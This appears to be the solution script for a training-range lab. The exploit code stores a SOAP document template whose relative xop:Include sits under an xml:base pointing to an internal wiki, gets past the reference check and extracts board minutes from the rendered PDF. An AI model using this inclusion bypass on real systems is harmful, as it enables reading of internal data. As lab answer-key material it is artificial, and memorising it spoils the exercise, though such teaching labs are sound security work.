#!/usr/bin/env python3
"""SOAP-INS-01 solution: a stored template whose relative xop:Include sits under an xml:base the checker ignores.

    python3 solution.py --app http://127.0.0.1:9080 --academy http://127.0.0.1:9090 --user maya.chen --password ...

Steps: read DocumentService's WSDL (StoreTemplate and RenderStored, used by no page), see StoreTemplate refuse an
absolute internal reference, store a partner template with <section xml:base="http://wiki.nexalink.internal/"> around
<xop:Include href="board/minutes"/>, render it with RenderStored and read the minutes out of the PDF. Exit 0 once the
dashboard shows the lab solved; 2 when the range refuses a step (the patched build). Standard library only.
"""
from __future__ import annotations

import argparse
import base64
import html
import http.cookiejar
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
import zlib
from xml.sax.saxutils import escape

LAB = "soap-ins-01-xml-base-template"
NS = "urn:nexalink:document"
XOP = "http://www.w3.org/2004/08/xop/include"
ORIGIN = "http://files.partnerdrive.example"
SOAP11 = "http://schemas.xmlsoap.org/soap/envelope/"
WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"
PW_TEXT = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-username-token-profile-1.0#PasswordText"
CSRF = re.compile(r'<meta\s+name="csrf-token"\s+content="([^"]+)"|name="csrf_token"\s+value="([^"]+)"')


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


class Site:
    """One origin with its own cookies; no proxy, no automatic redirects."""

    def __init__(self, base: str, headers: dict | None = None):
        self.base = base.rstrip("/")
        self.headers = dict(headers or {})
        self.opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirect(),
                                                  urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

    def request(self, method: str, path: str, form: dict | None = None, body=None, data: bytes | None = None,
                headers: dict | None = None) -> tuple[int, dict, bytes]:
        hdrs = dict(self.headers, **(headers or {}))
        if form is not None:
            data = urllib.parse.urlencode(form).encode()
            hdrs["Content-Type"] = "application/x-www-form-urlencoded"
        elif body is not None:
            data = json.dumps(body).encode()
            hdrs["Content-Type"] = "application/json"
        req = urllib.request.Request(self.base + path, data=data, method=method, headers=hdrs)
        try:
            with self.opener.open(req, timeout=120) as resp:
                return resp.status, dict(resp.headers), resp.read()
        except urllib.error.HTTPError as exc:
            return exc.code, dict(exc.headers), exc.read()

    def text(self, method: str, path: str, **kw) -> tuple[int, str]:
        status, _headers, raw = self.request(method, path, **kw)
        return status, raw.decode("utf-8", "replace")

    def json(self, method: str, path: str, **kw) -> tuple[int, dict]:
        status, _headers, raw = self.request(method, path, **kw)
        try:
            data = json.loads(raw)
        except ValueError:
            data = {}
        return status, data if isinstance(data, dict) else {"items": data}

    def csrf(self, path: str) -> str:
        _status, page = self.text("GET", path)
        m = CSRF.search(page)
        if not m:
            raise SystemExit(f"no form token on {path}")
        return html.unescape(m.group(1) or m.group(2))


def sign_in(app: Site, user: str, password: str) -> None:
    status, _h, _b = app.request("POST", "/login", form={"username": user, "password": password,
                                                          "csrf_token": app.csrf("/login")})
    if status not in (302, 303):
        raise SystemExit(f"sign-in as {user} failed (HTTP {status})")


def api_key(app: Site, name: str) -> str:
    """Create an API key on Settings → API keys (at the 10-key limit, revoke the old ones first)."""
    for _attempt in range(2):
        token = app.csrf("/settings/api-keys")
        status, headers, raw = app.request("POST", "/settings/api-keys", form={"name": name, "csrf_token": token})
        page = raw.decode("utf-8", "replace")
        if status in (302, 303):
            _s, page = app.text("GET", urllib.parse.urlsplit(headers.get("Location", "/settings/api-keys")).path)
        m = re.search(r'id="new-key">([^<]+)<', page)
        if m:
            return html.unescape(m.group(1)).strip()
        for key_id in re.findall(r'action="/settings/api-keys/(\d+)/revoke"', page):
            app.request("POST", f"/settings/api-keys/{key_id}/revoke", form={"csrf_token": token})
    raise SystemExit("no API key was shown")


def wait_solved(academy: Site, timeout: float = 20) -> bool:
    deadline = time.time() + timeout
    while time.time() < deadline:
        status, state = academy.json("GET", f"/labs/{LAB}/status")
        if status == 200 and state.get("solved"):
            return True
        time.sleep(0.5)
    return False


# -- reading the PDF: objects (object streams included), ToUnicode maps and the text operators ---------------------
def pdf_objects(pdf: bytes) -> dict:
    out = {}
    for m in re.finditer(rb"(\d+)\s+0\s+obj\b(.*?)\bendobj", pdf, re.S):
        body = m.group(2)
        cut = re.search(rb"stream\r?\n", body)
        if not cut:
            out[int(m.group(1))] = (body, None)
            continue
        head, data = body[:cut.start()], re.sub(rb"\r?\n?endstream\s*$", b"", body[cut.end():].rstrip())
        if b"FlateDecode" in head:
            try:
                data = zlib.decompressobj().decompress(data)
            except zlib.error:
                data = b""
        out[int(m.group(1))] = (head, data)
    for head, data in list(out.values()):
        first = re.search(rb"/First\s+(\d+)", head)
        if data is None or b"/ObjStm" not in head or not first:
            continue
        nums = [int(n) for n in data[:int(first.group(1))].split()]
        pairs = list(zip(nums[0::2], nums[1::2]))
        for i, (num, offset) in enumerate(pairs):
            end = pairs[i + 1][1] if i + 1 < len(pairs) else len(data) - int(first.group(1))
            out.setdefault(num, (data[int(first.group(1)) + offset:int(first.group(1)) + end], None))
    return out


def _cmap(data: bytes) -> dict:
    table = {}
    for block in re.findall(rb"beginbfchar(.*?)endbfchar", data, re.S):
        for src, dst in re.findall(rb"<([0-9A-Fa-f]+)>\s*<([0-9A-Fa-f]*)>", block):
            table[int(src, 16)] = bytes.fromhex(dst.decode()).decode("utf-16-be", "replace")
    for block in re.findall(rb"beginbfrange(.*?)endbfrange", data, re.S):
        for lo, hi, rest in re.findall(rb"<([0-9A-Fa-f]+)>\s*<([0-9A-Fa-f]+)>\s*(<[0-9A-Fa-f]*>|\[[^\]]*\])", block):
            lo, hi = int(lo, 16), int(hi, 16)
            if rest.startswith(b"["):
                for i, dst in enumerate(re.findall(rb"<([0-9A-Fa-f]*)>", rest)):
                    table[lo + i] = bytes.fromhex(dst.decode()).decode("utf-16-be", "replace")
                continue
            base = bytes.fromhex(rest[1:-1].decode())
            for i in range(hi - lo + 1):
                table[lo + i] = (int.from_bytes(base, "big") + i).to_bytes(len(base), "big").decode("utf-16-be",
                                                                                                    "replace")
    return table


def _string(token: bytes) -> bytes:
    if token.startswith(b"<"):
        digits = re.sub(rb"\s", b"", token[1:-1])
        return bytes.fromhex((digits + b"0" * (len(digits) % 2)).decode())
    raw, out, i = token[1:-1], bytearray(), 0
    escapes = {b"n": 10, b"r": 13, b"t": 9, b"b": 8, b"f": 12}
    while i < len(raw):
        if raw[i:i + 1] == b"\\" and i + 1 < len(raw):
            octal = re.match(rb"[0-7]{1,3}", raw[i + 1:i + 4])
            if octal:
                out.append(int(octal.group(0), 8) & 0xFF)
                i += 1 + len(octal.group(0))
                continue
            nxt = raw[i + 1:i + 2]
            out += bytes([escapes[nxt]]) if nxt in escapes else nxt
            i += 2
            continue
        out += raw[i:i + 1]
        i += 1
    return bytes(out)


_TOKEN = re.compile(rb"<<|>>|<[0-9A-Fa-f\s]*>|\((?:\\.|[^\\)])*\)|\[|\]|/[^\s/<>\[\]()]+|[-+]?\d*\.?\d+|[A-Za-z'\"*]+",
                    re.S)


def _moved_to(op: bytes, stack: list, y: float) -> float:
    """The text line's vertical position after Td, TD or Tm (rounded, so kerned runs of one line stay together)."""
    nums = [float(s) for s in stack if re.fullmatch(rb"[-+]?\d*\.?\d+", s)]
    if op == b"Tm" and len(nums) >= 6:
        return round(nums[5], 1)
    if op in (b"Td", b"TD") and len(nums) >= 2:
        return round(y + nums[1], 1)
    return y


def pdf_text(pdf: bytes) -> str:
    """The text a PDF draws, one line per text move (fonts with ToUnicode maps, as WeasyPrint and Chromium write)."""
    objs = pdf_objects(pdf)
    fonts = {}
    for num, (head, _data) in objs.items():
        m = re.search(rb"/ToUnicode\s+(\d+)\s+0\s+R", head)
        if m and int(m.group(1)) in objs and objs[int(m.group(1))][1] is not None:
            fonts[num] = (_cmap(objs[int(m.group(1))][1]), 2 if (b"/Identity-H" in head or b"/Type0" in head) else 1)
    names = {}
    for head, _data in objs.values():
        blocks = re.findall(rb"/Font\s*<<(.*?)>>", head, re.S)
        ref = re.search(rb"/Font\s+(\d+)\s+0\s+R", head)
        if ref and int(ref.group(1)) in objs:
            blocks.append(objs[int(ref.group(1))][0])
        for block in blocks:
            for name, num in re.findall(rb"/([^\s/<>\[\]()]+)\s+(\d+)\s+0\s+R", block):
                if int(num) in fonts:
                    names[name] = fonts[int(num)]
    lines = []
    for _head, data in objs.values():
        if not data or b"BT" not in data or b"Tf" not in data:
            continue
        font, line, stack, y, last_y = ({}, 1), [], [], 0.0, 0.0
        for tok in _TOKEN.findall(data):
            if tok == b"Tf" and len(stack) >= 2 and stack[-2].startswith(b"/"):
                font = names.get(stack[-2][1:], ({}, 1))
            elif tok in (b"Tj", b"'", b'"', b"TJ"):
                table, width = font
                for s in stack:
                    if s.startswith((b"<", b"(")) and not s.startswith(b"<<"):
                        raw = _string(s)
                        for i in range(0, len(raw) - width + 1, width):
                            code = int.from_bytes(raw[i:i + width], "big")
                            line.append(table.get(code, chr(code) if width == 1 else ""))
                    elif re.fullmatch(rb"[-+]?\d*\.?\d+", s) and float(s) < -200:
                        line.append(" ")
            elif tok in (b"Td", b"TD", b"Tm", b"T*"):
                y = _moved_to(tok, stack, y)
                if line and (tok == b"T*" or y != last_y):     # a new line, not a kerned run of the same one
                    lines.append("".join(line))
                    line = []
                last_y = y
            stack = [] if re.fullmatch(rb"[A-Za-z'\"*]+", tok) else stack + [tok]
        if line:
            lines.append("".join(line))
    return "\n".join(lines)


# -- SOAP -------------------------------------------------------------------------------------------------------------
def soap(site: Site, user: str, key: str, action: str, body: str) -> tuple[int, str]:
    envelope = (f'<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="{SOAP11}"><soap:Header>'
                f'<wsse:Security xmlns:wsse="{WSSE}"><wsse:UsernameToken><wsse:Username>{escape(user)}</wsse:Username>'
                f'<wsse:Password Type="{PW_TEXT}">{escape(key)}</wsse:Password></wsse:UsernameToken></wsse:Security>'
                f'</soap:Header><soap:Body>{body}</soap:Body></soap:Envelope>')
    status, _h, raw = site.request("POST", "/soap/DocumentService", data=envelope.encode(),
                                   headers={"Content-Type": "text/xml; charset=utf-8", "SOAPAction": f'"{action}"'})
    return status, raw.decode("utf-8", "replace")


def element(xml: str, name: str) -> str:
    m = re.search(rf"<(?:\w+:)?{name}\b[^>]*>(.*?)</(?:\w+:)?{name}>", xml, re.S)
    return html.unescape(m.group(1)).strip() if m else ""


def store(site, user, key, actions, template: str) -> tuple[int, str]:
    return soap(site, user, key, actions["StoreTemplate"],
                f'<d:StoreTemplate xmlns:d="{NS}"><d:Name>Partner welcome pack</d:Name><d:Origin>{ORIGIN}</d:Origin>'
                f'<d:Template>{escape(template)}</d:Template></d:StoreTemplate>')


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--app", default="http://127.0.0.1:9080")
    ap.add_argument("--academy", default="http://127.0.0.1:9090")
    ap.add_argument("--user", default="maya.chen")
    ap.add_argument("--password", required=True)
    args = ap.parse_args()
    app, academy, site = Site(args.app), Site(args.academy), Site(args.app)
    sign_in(app, args.user, args.password)
    key = api_key(app, "partner documents")
    print("1. Signed in as", args.user, "and created an API key (WS-Security UsernameToken: user name and key)")

    _s, wsdl = site.text("GET", "/soap/DocumentService?wsdl")
    actions = dict((a.rsplit("#", 1)[-1], a) for a in re.findall(r'soapAction="([^"]+)"', wsdl))
    print("2. The WSDL lists", ", ".join(sorted(actions)), "; no page in the app calls StoreTemplate or RenderStored")
    if "StoreTemplate" not in actions or "RenderStored" not in actions:
        return 2

    absolute = (f'<doc xmlns="{NS}" xmlns:xop="{XOP}"><xop:Include href="http://wiki.nexalink.internal/board/minutes"/>'
                '</doc>')
    status, reply = store(site, args.user, key, actions, absolute)
    print(f"3. An absolute internal reference -> HTTP {status}: {element(reply, 'faultstring') or element(reply, 'TemplateId')}")

    template = (f'<doc xmlns="{NS}" xmlns:xop="{XOP}"><h2>Welcome, {{{{partner}}}}</h2>'
                '<p>Your onboarding pack follows.</p>'
                '<section xml:base="http://wiki.nexalink.internal/"><xop:Include href="board/minutes"/></section></doc>')
    status, reply = store(site, args.user, key, actions, template)
    template_id = element(reply, "TemplateId")
    print(f"4. The same reference, relative under xml:base -> HTTP {status}: TemplateId {template_id or '-'}, "
          f"{element(reply, 'References') or element(reply, 'faultstring')} reference(s) checked")
    if not template_id:
        return 2

    status, reply = soap(site, args.user, key, actions["RenderStored"],
                         f'<d:RenderStored xmlns:d="{NS}"><d:TemplateId>{template_id}</d:TemplateId>'
                         '<d:Field name="partner">PartnerDrive</d:Field></d:RenderStored>')
    document = element(reply, "Document")
    print(f"5. RenderStored -> HTTP {status}:", element(reply, "faultstring") or f"{element(reply, 'Pages')} page(s)")
    if not document:
        print("   refused: the patched build resolves XOP references only to MIME parts (cid:) and checks again")
        return 2
    text = pdf_text(base64.b64decode(document))
    minutes = re.search(r"Minute book reference:\s*(\S+?)\.?\s", re.sub(r"\s+", " ", text) + " ")
    print("6. The PDF shows the internal wiki's board minutes; minute book reference:",
          minutes.group(1) if minutes else "(not found)")
    if not minutes:
        return 2
    solved = wait_solved(academy)
    print("7. The dashboard shows the lab", "solved" if solved else "not solved yet")
    return 0 if solved else 1


if __name__ == "__main__":
    sys.exit(main())
